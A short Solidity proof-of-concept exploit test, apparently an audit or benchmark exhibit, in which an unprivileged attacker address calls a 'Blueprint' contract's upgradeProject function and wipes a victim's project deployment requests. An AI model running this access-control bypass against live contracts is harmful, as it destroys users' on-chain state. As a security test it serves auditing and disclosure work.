// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    bytes32 constant PID = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Victim creates a project with a deployment request.
        vm.prank(VICTIM);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(PID, "base64Proposal", "serverURL");
        require(requestID != bytes32(0), "request failed");

        // Sanity: deployment list is populated.
        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(PID);
        assertGt(beforeList.length, 0, "expected deployment list before");

        // Attacker (unprivileged) wipes the project's request state.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, PID);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Harmful outcome: deployment request list is now empty.
        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(PID);
        assertEq(afterList.length, 0, "deployment list not wiped");
    }
}
